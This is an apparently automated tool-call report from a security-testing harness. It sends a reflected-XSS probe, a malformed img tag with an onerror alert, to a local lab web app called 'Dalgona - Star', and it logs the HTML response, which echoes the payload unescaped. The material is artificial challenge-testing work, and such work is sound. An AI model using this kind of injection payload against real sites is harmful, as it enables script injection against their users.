# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: test_malformed_tag_reflection
- **Call ID**: 3KY5TGYSZbMUF8N7LLrygtsHhVW

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=<img src=x onerror=alert('XSS')
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32798/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32798/page)
[info] request packet (225 bytes):
GET /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29 HTTP/1.1
Host: 127.0.0.1:32798
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32798 is open
[info] dns: 160ns, connect: 163.596µs, server: 186.324251ms, total: 187.407515ms
[info] response: HTTP/1.0 200 OK (body size: 939)
[info] request packet [size:225] saved to /home/djx/yakit-projects/temp/http-request-3985763851.txt
[info] response packet [size:1094] saved to /home/djx/yakit-projects/temp/http-response-888495834.txt
[info] response packet (1094 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 08 Dec 2026 12:27:46 GMT
Content-Length: 939


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <img src=x onerror=alert('XSS')
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
